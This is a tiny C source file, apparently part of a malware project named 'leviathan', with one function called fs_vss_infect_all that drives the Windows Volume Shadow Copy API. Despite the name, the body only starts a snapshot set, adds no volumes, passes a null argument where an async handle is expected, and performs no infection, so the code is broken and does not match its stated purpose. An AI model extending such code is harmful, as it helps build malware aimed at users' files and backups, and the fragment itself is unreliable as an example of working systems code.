#include "../include/leviathan.h"
void fs_vss_infect_all(void){IVssBackupComponents*p=0;CreateVssBackupComponents(&p);if(p){p->lpVtbl->InitializeForBackup(p,0);VSS_ID id;p->lpVtbl->StartSnapshotSet(p,&id);p->lpVtbl->DoSnapshotSet(p,0);p->lpVtbl->Release(p);}}
